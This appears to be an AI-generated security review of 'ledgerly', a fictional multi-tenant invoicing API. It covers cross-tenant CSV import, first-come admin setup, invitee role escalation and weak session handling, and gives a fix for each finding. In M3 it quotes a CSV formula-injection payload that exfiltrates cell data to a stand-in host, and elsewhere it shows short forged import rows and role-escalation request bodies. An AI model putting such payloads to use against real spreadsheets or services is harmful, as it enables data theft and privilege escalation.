> **Example output.** This is an unedited `/aer --yes` report on **ledgerly**, a small synthetic multi-tenant API built for AER's evals (`evals/fixture.sh`). The app and its bugs are fictional, so nothing here describes a real product. Generated with Claude Code (claude-opus-5-5) on 2026-12-10.

# Adversarial Architecture Review: ledgerly 0.4.0

Review date: 2026-12-09 · Commit `d841a34` · Scope: the whole repository (11 tracked files), with no focus restriction (`--yes`, non-interactive run).

> **Handling note:** This report describes exploitable weaknesses. Do not commit it to a public repository. The repository has no `.gitignore`.

---

## 1. Project brief

**What it is.** ledgerly is a multi-tenant invoicing API for small agencies. Each agency is a tenant. Users get in through a first-run `/setup` (the first admin) or through an admin-issued invite. They manage orders and invoices whose lifecycle is `draft → sent → paid|void`. They bulk-import orders from spreadsheets as CSV, and admins export a CSV for accounting. The README makes three explicit promises: every request is authenticated, **all data access is scoped to the caller's tenant**, and admin routes need the `admin` role. The product's core reliability promise is implied by the state machine: an invoice amount is locked once the invoice is sent, and `paid` and `void` are terminal.

**Crown jewels.**
1. Each tenant's order and invoice data: customers, amounts and status. This data is confidential and must keep its integrity.
2. Tenant isolation itself, which the README promises outright.
3. The admin role of each tenant, which controls who joins.
4. The integrity of the invoice state machine (the amount lock and terminal states), because finance depends on it.
5. Session cookies and user credentials.

**Trust boundaries.**
- Unauthenticated internet ↔ `/setup` and `/invites/accept`, which create users and sessions.
- Member ↔ admin inside a tenant (`requireRole`).
- Tenant ↔ tenant. There is one shared `orders` map keyed by a global `id`.
- HTTP request ↔ background import job. The authenticated context is dropped at this boundary.
- Untrusted CSV content ↔ the order store, and order store ↔ the accounting spreadsheet (the export).

**Riskiest flows.**
1. CSV import: `src/routes/imports.js:5` → `src/jobs/importOrders.js:5` → `src/db.js:19`.
2. First-run setup: `src/routes/setup.js:5`.
3. Invite accept: `src/routes/invites.js:18`.
4. Order update and state machine: `src/routes/orders.js:20`.
5. Accounting export: `src/routes/admin.js:5`.
6. Session establishment: `src/server.js:7` and `src/middleware/auth.js:3`.

**Active lenses.**
- **Multi-tenant**: `tenantId` sits on every record and is scoped in `db.getOrder` and `db.listOrders`.
- **Identity & sessions**: invites, first-run setup, and `cookie-session` in `package.json` and `server.js:7`.
- **Inbound integrations**: CSV file import through `csv-parse`.
- **Money & quotas** (adapted to an invoice ledger): invoice amounts, the paid status and the amount lock.
- Off, because there is no evidence for them: Secrets & crypto (the only crypto use is invite token generation), AI agents, Desktop, CLI, Native & unsafe, Infra as code.

**Product-specific questions.** Each is answered in §7, §6 or §13.
- Q1. Can tenant A read, modify or delete tenant B's orders through any path, not just `/orders`?
- Q2. Is the tenant used by the import job derived from the session or from the file?
- Q3. Can two honest tenants who import spreadsheets with overlapping invoice numbers corrupt each other?
- Q4. Who may become the first admin of a tenant, and what stops a stranger from doing it first?
- Q5. Can an invitee choose their own role?
- Q6. Do invites expire, get bound to the invited email, or get revoked?
- Q7. Can the amount of a `sent` or `paid` invoice change through any path?
- Q8. Can an invoice leave a terminal state (`paid` or `void`)?
- Q9. Can a member perform admin-only data operations?
- Q10. Is the accounting export safe to open in Excel or Sheets?
- Q11. Can a user log in again after the cookie is lost, and are passwords stored safely?
- Q12. Can a stolen session cookie be revoked?
- Q13. Can a tenant's existence and claim status be enumerated?
- Q14. What happens if an import is malformed or only partially valid, and can the user find out?
- Q15. Can any authenticated user degrade the service for all tenants?
- Q16. What does the server do if `SESSION_SECRET` is unset?

**Out of scope.** Production infrastructure and deployment (there are no manifests). The real Postgres schema (`db.js` is an in-memory stand-in, so database constraints and RLS can't be assessed). Email delivery of invites (not implemented). Runtime demonstration: shell execution was not approved in this non-interactive run, so every finding is **confirmed by reading**, not demonstrated.

---

## 2. Executive verdict

**The tenant-isolation promise is false today.** Any authenticated member of any tenant can write, overwrite, re-home or orphan orders belonging to any other tenant through the CSV import. The same thing happens by accident when two honest agencies import spreadsheets that reuse invoice numbers. Combined with the unauthenticated, first-come `/setup`, a stranger can do all of this without being invited anywhere. The invite flow also lets any invitee make themselves admin.

The application is small, and the read paths (`getOrder` and `listOrders`) are scoped correctly. That pattern is right and worth keeping. The design failures are these:

1. Tenant scoping lives in individual query helpers that the caller has to remember to use, and the one "background-only" helper does not use it.
2. Trust bootstrap (first admin, invite role) is decided by request bodies.
3. Business invariants live in a route-local validator instead of the domain layer, so any other write path skips them.

None of these needs a rewrite. All of them need fixing before any real customer data enters the system. **The product is not ready for multi-tenant production in its current form.**

---

## 3. Product and stack discovery

| Item | Finding |
|---|---|
| Language/runtime | Node.js (CommonJS). No `engines` field. |
| Framework | Express `^4.21.0` |
| Dependencies | `express`, `csv-parse ^5.5.6`, `cookie-session ^2.1.0`. **No lockfile.** |
| Storage | In-memory `Map`s (`src/db.js:2-6`), "standing in for Postgres". Seeded with two tenants and **zero users**. |
| Auth | Signed client-side cookie session (`cookie-session`) holding `userId`. The user is re-fetched on every request (`auth.js:4`). |
| Roles | `admin` and `member`, checked by exact string compare (`auth.js:11`). |
| Endpoints | `POST /setup`, `POST /invites`, `POST /invites/accept`, `GET/PATCH /orders[/:id]`, `POST /imports`, `GET /admin/export` |
| Background work | `setImmediate` in-process "job" (`importOrders.js:22`) |
| Tests / CI / build / release | None |
| Login / logout / password reset | **None** |

### Documented claims the code does not back up

| README claim | Reality | Evidence |
|---|---|---|
| "Every request is authenticated with a session cookie" | `/setup` and `/invites/accept` are unauthenticated and *create* sessions. That is intentional, but `/setup` has no other credential either. | `server.js:9-10`, `setup.js:5` |
| "**All data access is scoped to the caller's tenant.** No user can read or write another tenant's orders." | False. Import writes to whatever tenant the CSV names and overwrites orders by global ID. | `importOrders.js:8-14`, `db.js:19` |
| "Admin routes require the `admin` role" | True for `/admin` and `POST /invites`. But the bulk write (`/imports`) is open to members, and the admin-only export returns the same data members already get from `GET /orders`. | `server.js:12`, `orders.js:13` |
| "New tenants are provisioned by our sales team; the first admin then signs up through `/setup`" | No provisioning path exists (tenants are hard-coded), and *anyone* can be "the first admin". Nothing ties the signer-up to the customer sales spoke to. | `db.js:2`, `setup.js:5-11` |
| (Implied) users have passwords | Passwords are stored in plaintext and never checked. There is no login route. | `setup.js:9`, `invites.js:23` |

---

## 4. Current architecture assessment

```mermaid
flowchart LR
  subgraph Internet
    anon[Unauthenticated client]
    mem[Member session]
    adm[Admin session]
  end
  anon -->|POST /setup tenantId,email,pw| setup[setup.js]
  anon -->|POST /invites/accept token,pw,role| accept[invites.js accept]
  adm -->|POST /invites| inv[invites.js create]
  mem -->|GET/PATCH /orders| orders[orders.js + validateOrderUpdate]
  mem -->|POST /imports CSV| imports[imports.js]
  adm -->|GET /admin/export| export[admin.js]
  imports -->|csv text only - session context dropped| job[importOrders.runImport]
  setup --> users[(users Map)]
  accept --> users
  inv --> invites[(invites Map)]
  orders -->|getOrder/updateOrder tenant-scoped| ordersdb[(orders Map, global id key)]
  job -->|upsertOrder NOT tenant-scoped, NO validation| ordersdb
  export -->|listOrders tenant-scoped, unescaped CSV| sheet[Accounting spreadsheet]
```

**What holds up:**
- `getOrder`, `listOrders` and `updateOrder` take `tenantId` from `req.user`, never from the request (`orders.js:13-25`).
- `requireAuth` re-reads the user on every request, so a role change in the DB takes effect immediately.
- Invite tokens are 192-bit CSPRNG values (`invites.js:9`).
- `sameSite: 'lax'`, together with JSON/`text/csv` body parsers, removes the realistic cross-site form CSRF vectors. A cross-origin request with those content types needs a CORS preflight, and the app answers none.

**What doesn't:**
- Tenant scoping is a convention in each function, not something the data layer enforces.
- `upsertOrder` is a privileged escape hatch reachable from user input.
- Invariants live in a route.
- Trust bootstrap relies on the request body.
- There is no credential lifecycle at all.

---

## 5. Security and threat model

**Trust assumptions:** the Express process and host are trusted; `SESSION_SECRET` is secret and set; TLS terminates in front of the app (it is not configured here).

| # | Attacker | Reach | Action | Intended control | Enforced? | Impact | Realism |
|---|---|---|---|---|---|---|---|
| T1 | Any member of any tenant | `POST /imports` | Forge, overwrite, re-home or erase orders in other tenants | Tenant scoping | **No**: `importOrders.js:10`, `db.js:19` | Cross-tenant integrity and availability loss | Realistic |
| T2 | Honest tenant (no attacker) | `POST /imports` | Overwrites another tenant's same-ID orders | Tenant-scoped primary key | **No**: global `orders` Map keyed by CSV `id` | Silent cross-tenant data destruction | Realistic, likely |
| T3 | Unauthenticated stranger | `POST /setup` | Becomes admin of any tenant with zero users | Provisioning secret or first-admin binding | **No**: `setup.js:6-9` | Tenant takeover, then T1 | Realistic during the provisioning window. Both seeded tenants are claimable at boot. |
| T4 | Invitee, or anyone holding a leaked invite link | `POST /invites/accept` | Picks `role: "admin"` | Server-side role from invite | **No**: `invites.js:25` | Privilege escalation to tenant admin | Realistic |
| T5 | Member | `POST /imports` | Changes amount or status of sent or paid invoices | State machine | **No**: import skips `validateOrderUpdate` | Financial record tampering | Realistic |
| T6 | Member, or any cross-tenant importer (T1) | `customer` field | Injects formulas into the accounting export | Output encoding | **No**: `admin.js:7` | Formula execution or exfiltration in the accountant's spreadsheet | Realistic |
| T7 | Cookie thief (XSS on a sibling app, malware, shared machine) | Session cookie | Replays the session indefinitely | Revocation or expiry | **No**: no `maxAge`, stateless cookie, no logout | Persistent account access | Realistic once a cookie leaks |
| T8 | Anyone with DB or backup access | users store | Reads passwords | Password hashing | **No**: plaintext | Credential reuse across services | Realistic once Postgres exists |
| T9 | Member | `POST /imports` (2 MB) | Repeated synchronous parses block the event loop | Rate limit or worker isolation | **No** | Latency or DoS for all tenants | Theoretical-to-realistic, depending on CSV shape |

---

## 6. Critical findings

Severity counts: **Critical 1 · High 2 · Medium 5 · Low 5 · Informational 4**

### Confirmed vulnerabilities

#### C1. CSV import writes across tenants and re-homes other tenants' orders (Critical)
- **Category:** Broken access control / multi-tenant isolation
- **Location:** `src/jobs/importOrders.js:5-17` (`runImport`), `src/db.js:19` (`upsertOrder`), `src/routes/imports.js:5-8`
- **Evidence:**
  - `tenantId: row.tenant_id` (`importOrders.js:10`) takes the tenant from the uploaded file.
  - `enqueueImport(csv, meta)` receives `{ requestedBy: req.user.id }` but never uses `meta` (`importOrders.js:20-22`), so the caller's tenant never reaches the job.
  - `upsertOrder` does `orders.set(o.id, { ...(orders.get(o.id) || {}), ...o })`. It merges into whatever order already has that global ID, in any tenant.
  - `/imports` has only `requireAuth`, with no role check (`server.js:12`).
- **Attack scenarios:**
  1. *Inject:* a member uploads `id,tenant_id,customer,amount,status\nX1,t_globex,Fake Co,99999,sent`. A fabricated invoice appears in Globex's ledger.
  2. *Hijack and erase:* the attacker uploads a row with a victim order's ID and `tenant_id = own tenant`. The merge rewrites `tenantId`, so the order disappears from the victim's ledger. The row always sets all five fields (`customer`, `amount` (`NaN` if absent) and `status` (defaulting to `draft`)), and object spread copies `undefined` values, so the victim's customer, amount and status are **overwritten, not disclosed**. Only extra fields previously added through `PATCH` mass assignment (M2) carry over to the attacker.
  3. *Destroy:* an upload with no `tenant_id` column sets `tenantId: undefined`, so the order becomes invisible to everyone. Rows with no `id` all merge into the Map key `undefined`.
  4. *Accidental (no attacker):* Acme imports `INV-001…` and Globex later imports `INV-001…` with its own (correct) `tenant_id`. Acme's orders are silently replaced by Globex's rows and moved to Globex. Acme loses its invoices without any error.
- **Preconditions:** any authenticated user in any tenant (see H1: even that can be obtained without an invite). Order IDs are chosen by tenants, and are typically sequential spreadsheet invoice numbers, which makes them easy to guess.
- **Impact:** total loss of the README's isolation guarantee for **integrity and availability** across all tenants. Any member can forge, overwrite or erase any tenant's invoices. Cross-tenant *reads* through this path are limited to extra fields from M2.
- **Why protections don't stop it:** tenant scoping exists only in `getOrder`, `listOrders` and `updateOrder`. The comment "Used by background jobs only" on `upsertOrder` describes the caller, not a control, and the job is fed raw user input.
- **Fix:**
  - Pass `req.user.tenantId` into the job and ignore or reject any `tenant_id` column (reject the file if the column is present and doesn't match).
  - Make the storage key `(tenantId, id)`, or generate server-side IDs and keep the customer's invoice number as a separate tenant-unique field.
  - Make `upsertOrder` require `tenantId` and refuse to touch a row owned by another tenant.
  - Restrict import to admins.
- **Complexity:** Low · **Regression risk:** Low–Medium (the CSV format changes) · **Priority:** Fix immediately
- **Verification:** Confirmed by reading

### Confirmed architectural weaknesses (High)

#### H1. First-come `/setup` lets a stranger claim admin of any unclaimed tenant (High)
- **Category:** Authentication / trust bootstrap ("first write establishes trust")
- **Location:** `src/routes/setup.js:5-11`, `src/db.js:2-3`
- **Evidence:** The only checks are that the tenant exists and that `countUsers(tenant.id) > 0` is false. No provisioning token, signed link or email binding exists. Tenant IDs are predictable slugs (`t_acme`, `t_globex`), and both seeded tenants start with zero users.
- **Scenario:** Sales provisions `t_newagency`. Before the customer opens the welcome email, an attacker POSTs `{tenantId:"t_newagency", email, password}` and becomes its admin. The real customer gets a 409 "already set up". The attacker now controls invites and, through C1, every other tenant's orders.
- **Preconditions:** the attacker guesses or enumerates a tenant ID (see L1) during the window between provisioning and first sign-up. At boot the window is open for every tenant.
- **Impact:** full takeover of a tenant, and a foothold that requires no invite for C1.
- **Fix:** Provisioning issues a single-use, high-entropy setup token (stored hashed and expiring) bound to the customer's email. `/setup` requires that token, not a `tenantId`. Inside a transaction, insert the first admin with a unique partial index on `(tenant_id) WHERE role='admin'`, or with a `tenants.setup_completed_at` column claimed with `UPDATE … WHERE setup_completed_at IS NULL`.
- **Complexity:** Low–Medium · **Regression risk:** Low · **Priority:** Fix immediately
- **Verification:** Confirmed by reading. The check-then-create race is currently impossible because the handler is synchronous over an in-memory Map. It becomes a real TOCTOU (two admins) on async Postgres.

#### H2. Invitee chooses their own role (High)
- **Category:** Privilege escalation / mass assignment
- **Location:** `src/routes/invites.js:25`
- **Evidence:** `role: req.body.role || invite.role`. The invite is created with `role: 'member'` (`invites.js:12`), but the accept body overrides it.
- **Scenario:** An invitee POSTs `{token, password, role:"admin"}` and is admin on arrival. Anyone who obtains the link (forwarded email, mail scanner logs, a browser history sync) can do the same, because the invite is not bound to a proof of email ownership beyond the token itself and it never expires.
- **Impact:** a member-level invite becomes tenant admin, which allows issuing more invites and running the admin export.
- **Fix:** Use only `invite.role`. Validate `role ∈ {admin, member}` at creation. Add `expiresAt`, delete the invite atomically on use (`DELETE … RETURNING`), and add a revoke endpoint.
- **Complexity:** Trivial · **Regression risk:** None · **Priority:** Fix immediately
- **Verification:** Confirmed by reading

### Medium

#### M1. Import bypasses the invoice state machine and amount lock (Medium)
- **Location:** `importOrders.js:8-14` versus `orders.js:4-11`
- **Evidence:** `validateOrderUpdate` runs only in `PATCH /orders/:id`. Import upserts any `amount` (including `NaN` from `Number("abc")` and negatives) and any `status` string (default `draft`).
- **Scenario:**
  - Within their own tenant, a member re-imports `INV-7,<own tenant>,Client,1,paid` and changes a sent invoice's amount, or flips `void` back to `paid`.
  - Importing `status: "pending"` (not in `ALLOWED`) makes any later status PATCH on that order throw at `ALLOWED[order.status].includes` → 500 (see L2).
- **Impact:** the financial invariants ("amount locked after sending", terminal `paid`/`void`) don't hold. Audit trails of invoice history are unreliable.
- **Fix:** Move invariants into one domain function (`applyOrderChange(existing, patch, actor)`) that every write path calls, imports included. For an existing ID, import should be insert-only or go through the same transition rules. Validate `amount` as a finite non-negative decimal (integer cents) and `status` against an enum.
- **Complexity:** Low · **Regression risk:** Low · **Priority:** Before next release
- **Verification:** Confirmed by reading

#### M2. `PATCH /orders/:id` passes the whole request body to storage (mass assignment) (Medium)
- **Location:** `orders.js:6-11`, `orders.js:25`, `db.js:17`
- **Evidence:** The validator is a denylist of three keys. `updateOrder` spreads the entire `req.body` into the stored object. `amount` is not type-checked while the order is in draft (a string or negative value is accepted).
- **Scenario:**
  - `{"id":"other"}` makes the stored object's `id` disagree with its Map key. That breaks export and client references.
  - Arbitrary attacker-chosen fields (`{"approvedBy":"cfo"}`) become part of the record and are echoed to all tenant users.
  - `{"amount":"-5000"}` on a draft is stored as-is.
- **Impact:** data integrity, and a latent escalation path as soon as any field is added to orders that the server trusts (for example `paidAt` or `createdBy`).
- **Fix:** Use an allowlist schema (`customer`, `amount`, `status`) with type validation (zod, ajv or similar), and reject unknown keys.
- **Complexity:** Low · **Regression risk:** Low · **Priority:** Before next release
- **Verification:** Confirmed by reading

#### M3. The accounting export is unescaped CSV, which allows formula injection and column corruption (Medium)
- **Location:** `src/routes/admin.js:7`
- **Evidence:** `[o.id, o.customer, o.amount, o.status].join(',')` does no quoting and does not neutralise a leading `=`, `+`, `-`, `@`, tab or CR.
- **Scenario:** A member (or a cross-tenant importer via C1, or `PATCH` on `customer`) sets `customer` to `=HYPERLINK("https://evil/?d="&B2:B999,"Open")` or a value containing a comma or newline. The accountant opens the export in Excel or Sheets. Formulas run, or columns shift so amounts land in the wrong column.
- **Impact:** data exfiltration from the accountant's workbook, and wrong figures in accounting.
- **Fix:** Use `csv-stringify` (a separate package from the same project as csv-parse) with quoting. Prefix cells that start with `= + - @ \t \r` with `'`. Validate `customer` on input.
- **Complexity:** Trivial · **Regression risk:** Low · **Priority:** Before next release
- **Verification:** Confirmed by reading

#### M4. Plaintext passwords and no login path (Medium)
- **Location:** `setup.js:9`, `invites.js:23`, `db.js:11`
- **Evidence:** `password: req.body.password` is stored verbatim. No length or presence check is made (`undefined` is accepted). No `/login`, `/logout` or reset route exists, so the stored password is never verified. A user whose cookie expires or is cleared is locked out for good, and the only recovery is a new invite from an admin, or a database edit for the last admin.
- **Impact:** Once this moves to Postgres, any DB read, backup or log of user rows exposes reusable passwords. Operationally, account recovery doesn't exist.
- **Fix:** Hash with argon2id or bcrypt at creation, enforce a minimum policy, add login with rate limiting and logout, and add a reset flow (or delegate to an IdP).
- **Complexity:** Medium · **Regression risk:** Low · **Priority:** Before next release
- **Verification:** Confirmed by reading

#### M5. Session cookies never expire, can't be revoked, and lack `secure` (Medium)
- **Location:** `src/server.js:7`
- **Evidence:** `cookie-session` is configured with no `maxAge`/`expires`, no `secure`, and no server-side session record. The signed cookie `{userId}` stays valid for as long as `SESSION_SECRET` is unchanged.
- **Scenario:** A stolen `sid` cookie (shared machine, a proxy without TLS since `secure` is absent, malware) grants indefinite access. Deleting the user is the only kill switch, and there's no API for that either. Rotating the secret logs out every user in every tenant.
- **Fix:** Use server-side sessions (a session table holding an opaque ID) with idle and absolute expiry, `secure: true`, `app.set('trust proxy', 1)` behind TLS, logout that deletes the row, and "log out all sessions" on password change or role change.
- **Complexity:** Medium · **Regression risk:** Low · **Priority:** Before next release
- **Verification:** Confirmed by reading

### Low

#### L1. `/setup` lets anyone enumerate tenants and their claim status (Low)
- **Location:** `setup.js:7-8`
- **Evidence:** It returns 404 for an unknown tenant, 409 for a claimed tenant and 201 for an unclaimed one, with no rate limit. Tenant IDs follow `t_<name>`, so agency names are easy to guess.
- **Impact:** this is the reconnaissance step for H1. **Fix:** H1's token-based setup removes the oracle. **Verification:** Confirmed by reading

#### L2. An unknown status makes an order un-patchable (500) (Low)
- **Location:** `orders.js:8`
- **Evidence:** `ALLOWED[order.status].includes(...)` throws a TypeError when the status was imported as something outside `ALLOWED` (M1). Inherited names such as `status: "constructor"` resolve to a function, and `.includes` then fails.
- **Impact:** the order is stuck and the request returns 500. With Express's default handler outside production, the response includes a stack trace. **Fix:** use the enum validation from M1, and `Object.hasOwn(ALLOWED, …)`. **Verification:** Confirmed by reading

#### L3. Invites have no expiry, revocation or email binding (Low)
- **Location:** `invites.js:7-30`
- **Evidence:** Tokens never expire, there is no list or revoke route, `email` is unvalidated (`undefined` is accepted), and nothing checks whether a user with that email already exists. The token is returned in the API response. That is probably intended for email sending, but it now sits in any client or log that records responses.
- **Impact:** forgotten invites stay usable indefinitely, which raises the value of H2. **Fix:** add `expiresAt`, revocation, a uniqueness check on `(tenantId,email)`, and deliver the token out of band. **Verification:** Confirmed by reading

#### L4. Import jobs are fire-and-forget: no status, no audit, synchronous parse (Low)
- **Location:** `importOrders.js:19-24`
- **Evidence:**
  - `jobId` can't be queried.
  - Failures go only to `console.error`.
  - `meta.requestedBy` is discarded, so no audit trail records who imported what.
  - Parsing 2 MB synchronously inside `setImmediate` still runs on the main event loop.
  - Jobs live in process memory and are lost on restart.
  - A parse error aborts the whole file. That is atomic by accident, because `parse` completes before any writes. The upsert loop itself has no transaction once it runs on Postgres.
- **Impact:** users can't tell whether a migration worked. Any member can repeatedly stall the API for all tenants (T9). Tampering leaves no forensic trail.
- **Fix:** Use a persistent job table (`status`, `requestedBy`, `tenantId`, row errors) and a worker process or queue. Wrap the import in one DB transaction and add a per-tenant rate limit. **Verification:** Confirmed by reading

#### L5. No lockfile, no tests, no CI (Low)
- **Location:** `package.json`
- **Evidence:** Caret ranges with no `package-lock.json`, so every install resolves fresh transitive versions. No `engines` field, no test suite, no CI, so nothing stops a change from reaching production untested. `npm audit` could not be run (no lockfile, and no shell approval).
- **Fix:** commit a lockfile, use `npm ci` in CI, add a test suite covering the invariants in §7, and require CI to pass before merge. **Verification:** Confirmed by reading

### Informational

- **I1. The admin-only export gate is cosmetic.** `GET /orders` (`orders.js:13`) already returns full order objects to every member. Decide whether members should see all orders. If they should, drop the claim that export is a privileged operation. If not, scope `GET /orders`.
- **I2. Behaviour with `SESSION_SECRET` unset is plausible but unverified.** cookie-session 2.x is expected to throw `.keys required.` at startup when no key is given, which would fail closed. That couldn't be confirmed without installed modules. Add an explicit startup assertion with a minimum length anyway.
- **I3. Check-then-act races become real on Postgres.** `setup.js:8-9` (count, then insert) and `invites.js:19-27` (get, create, delete) are race-free only because the in-memory handlers are synchronous. Once these are async DB calls, concurrent requests can create two first admins or redeem one invite twice. Use constraints and `DELETE … RETURNING`.
- **I4. Missing hardening.** No `app.disable('x-powered-by')`, no security headers, no rate limiting on any unauthenticated route, no centralized error handler, and no request logging or audit log for role-relevant actions.

---

## 7. Cross-component vulnerabilities

**Chain A: a stranger reaches every tenant's ledger (H1 → C1).**
Unauthenticated `POST /setup {tenantId:"t_<guess>"}` → the attacker gets an admin session for an unclaimed tenant (`setup.js:8-10`) → `POST /imports` with rows carrying victim tenants' `tenant_id` or victim order IDs (`importOrders.js:10`, `db.js:19`) → fake invoices are injected into other tenants, or real ones are overwritten, re-homed or erased. No invite and no insider are needed. At boot both seeded tenants are claimable.

**Chain B: the request context is dropped at the job boundary.** The HTTP layer knows `req.user.tenantId`. The job receives only the CSV, plus `meta`, which it ignores. Every guard the request path relies on (tenant scope, role, state machine) stays behind in the HTTP layer. This is the classic "validated in one path, skipped in the parallel path" failure: `PATCH` enforces the invariants, and import, a second write path into the same table, enforces none.

**Chain C: import → export → accountant (M1/C1 → M3).** Untrusted CSV text, possibly from *another tenant* through C1, is stored without validation and then emitted verbatim into a CSV file that a finance person opens in a spreadsheet. Two features that are each low-risk combine into formula execution on the accountant's machine.

**Chain D: invite → role → admin capabilities (H2 + L3).** An invite created as `member` becomes `admin` at accept time. Because invites never expire and aren't revocable, every invite ever sent is a standing admin credential for whoever holds the link.

**Chain E: honest collision (C1, no attacker).** The global ID namespace plus merge-upsert means two customers' ordinary migrations corrupt each other. This will happen in normal use.

### Answers to brief questions
- **Q1:** Modify and delete: yes, through `/imports` (C1). Read: no, except extra fields added through M2. The `/orders` paths are correctly scoped.
- **Q2:** From the file (`row.tenant_id`).
- **Q3:** Yes. Overlapping IDs overwrite and re-home orders (C1, Chain E).
- **Q4:** Anyone who knows or guesses the tenant ID, first come, first served (H1).
- **Q5:** Yes (H2).
- **Q6:** No, on all three counts (L3).
- **Q7:** Yes, through import (M1). `PATCH` blocks it.
- **Q8:** Yes, through import (M1). `PATCH` blocks it.
- **Q9:** Yes. Members can bulk-import, and they can read everything the admin export contains (I1).
- **Q10:** No (M3).
- **Q11:** No login exists, and passwords are plaintext (M4).
- **Q12:** No (M5).
- **Q13:** Yes (L1).
- **Q14:** A parse error drops the whole file and is logged only server-side. Semantically invalid rows (NaN amount, unknown status) are accepted silently, and the user has no way to learn the job's outcome (L4).
- **Q15:** Plausibly, through repeated 2 MB synchronous parses (L4/T9). Not measured.
- **Q16:** Likely fails closed at startup, but unverified (I2).

---

## 8. Reliability and performance

- **Data store:** in-memory Maps, so every restart loses all tenants' data, users and pending invites. The README frames this as a stand-in. Nothing in the code (no repository interface, no migrations, no transactions) prepares for Postgres, so every check-then-act becomes a race on migration (I3).
- **O(n) full scans:** `countUsers` and `listOrders` scan *all tenants'* records on each call (`db.js:10,16`). That's harmless at this size. The lesson for Postgres is to index `(tenant_id)` and `(tenant_id, id)`.
- **Import:** synchronous parse on the main thread, no backpressure, no per-tenant concurrency limit, results that can't be observed, and loss on crash (L4). Number coercion silently produces `NaN`.
- **Error handling:** no error middleware. The TypeError in L2 surfaces as 500s, with stack traces outside `NODE_ENV=production`.
- **No graceful shutdown or health endpoint:** `app.listen` with no signal handling, so in-flight imports are dropped on deploy.
- **Money as floats:** `Number(row.amount)` stores floating-point currency. Rounding errors will reach totals once anything sums these values.

## 9. Dependencies and supply chain

- Three direct dependencies, all mainstream and widely used. Their capabilities fit what they're used for. Install scripts and package contents are **unverified**, because nothing is installed.
- **No lockfile:** builds aren't reproducible, and a compromised transitive release would be picked up automatically.
- **No CI, tests or release process:** any commit can ship. Nothing guards the invariants listed in §7.
- I couldn't run `npm audit` (no lockfile, and no command execution was approved). Run `npm audit --omit=dev` once a lockfile exists.
- `cookie-session` puts session state on the client. That is acceptable for an ID-only payload, but it removes revocation (M5). Moving to `express-session` with a DB store, or to an IdP, is the main dependency change worth making.

## 10. Top 10 architectural weaknesses

1. Tenant scoping is opt-in per DB helper. One unscoped helper (`upsertOrder`) breaks isolation (C1).
2. A global, user-chosen primary key for a multi-tenant table (C1, Chain E).
3. Business invariants live in a single route instead of the domain layer, so parallel write paths skip them (M1).
4. Trust bootstrap (first admin) has no secret: it's "whoever is first" (H1).
5. Authorization data (the role) is taken from request bodies (H2, M2).
6. Background jobs don't carry an authenticated principal or tenant (Chain B).
7. No credential lifecycle: plaintext passwords, no login, no revocation, no expiry (M4, M5, L3).
8. Output to a finance tool has no encoding (M3).
9. Denylist validation instead of an allowlist schema (M2).
10. No tests or CI enforcing any of the README's security claims (L5).

## 11. Recommended target architecture

**Keep:** Express. The small route-per-resource layout. Deriving `tenantId` from the session, never from the request, on read paths. Re-fetching the user on every request. CSPRNG invite tokens. `sameSite` cookies.

**Change:**

```mermaid
flowchart LR
  client --> mw[authn: server-side session store<br/>+ secure cookie, expiry, logout]
  mw --> ctx[RequestContext tenantId, userId, role]
  ctx --> routes[routes: allowlist schemas zod]
  routes --> domain[OrderService: single place for<br/>transitions, amount lock, validation]
  routes --> q[(jobs table: tenantId, requestedBy, status)]
  q --> worker[import worker: loads ctx from job row,<br/>calls OrderService per row, one tx]
  domain --> repo[TenantRepository tenantId bound at construction]
  worker --> domain
  repo --> pg[(Postgres: PK tenant_id,id + RLS on tenant_id)]
  prov[provisioning: hashed one-time setup token<br/>bound to email, expiry] --> setup[/setup token/]
  setup --> pg
```

- **Tenant-bound repository:** `repoFor(ctx)` returns an object whose every method is already scoped, so no unscoped write function exists. Back it with Postgres RLS (`SET app.tenant_id` per transaction) as defence in depth. That way a forgotten `WHERE` fails closed.
- **Composite keys:** `PRIMARY KEY (tenant_id, id)`, with server-generated UUIDs, plus a separate `invoice_number` that is unique per tenant.
- **One domain service** owns all order mutations. Import, PATCH and future integrations call it, so none can bypass it.
- **Jobs carry the principal:** a `jobs` row stores `tenant_id` and `requested_by`. The worker builds the context from the job row, never from file content.
- **Bootstrap by capability:** provisioning creates a hashed, expiring setup token. `/setup` consumes it atomically. The role comes only from the invite row.
- **Credentials:** argon2id plus login, logout and reset, or delegate to an OIDC provider. That fits small agencies and removes the M4 and M5 work entirely.
- **Output encoding:** `csv-stringify` with formula neutralisation.

A rewrite isn't justified. Every change fits the existing ~150 lines and module layout.

## 12. Prioritized roadmap

**Fix immediately (before any real tenant data):**
1. C1: take the tenant from the session in imports, ignore or reject `tenant_id`, scope `upsertOrder`, use a composite key, and make import admin-only.
2. H2: drop `req.body.role`.
3. H1: require a one-time provisioning token for `/setup`.

**Fix before the next release:**
- M1: shared domain validation for import.
- M2: allowlist schemas.
- M3: safe CSV export.
- M4: hashed passwords and login/logout.
- M5: session expiry, `secure` and revocation.
- L3: invite expiry and revocation.
- L5: lockfile and CI, with tests asserting every README security claim (cross-tenant import, invitee role, setup without token).

**Fix before scaling / moving to Postgres:**
- I3: constraints instead of check-then-act.
- RLS, persistent jobs table and worker (L4).
- Integer-cents money.
- Per-tenant rate limits.
- Error middleware and audit log.
- Graceful shutdown.

**Strategic improvements:**
- An OIDC/SSO identity provider instead of home-grown credentials.
- An append-only invoice event log, so paid and void history is provable.
- Row-level error reporting for imports.

**Not worth implementing:**
- Encrypting order fields at rest at the application level. It adds key management without addressing any threat found here.
- Per-tenant databases. RLS plus composite keys give the isolation needed at this scale.
- A microservice split of the import worker before the domain service exists.

## 13. Coverage

- **Inspected:** every tracked file: `README.md`, `package.json`, `src/server.js`, `src/db.js`, `src/middleware/auth.js`, `src/routes/{setup,invites,orders,imports,admin}.js` and `src/jobs/importOrders.js`. The git history is a single commit, `d841a34`. The untracked `.claude/settings.local.json` was not reviewed because it is tool config, not product code.
- **Not inspected:**
  - Installed dependency source. Nothing is installed.
  - `npm audit`. No lockfile, and no shell approval.
  - Runtime behaviour. Command execution was denied in this non-interactive session, so **no finding was demonstrated**. All are "Confirmed by reading", except I2 and Q15, which are plausible but unverified.
- **Uncertain:**
  - The real Postgres schema and constraints, which might mitigate C1, I3 or L2.
  - Whether a reverse proxy adds TLS, rate limiting or security headers.
  - How invite tokens reach invitees.
  - cookie-session's exact behaviour without a secret (I2).
- **Brief questions not fully answered:**
  - Q15: the DoS magnitude was not measured.
  - Q16: inferred, not verified.

---

## Five-year answer

**Change today:**
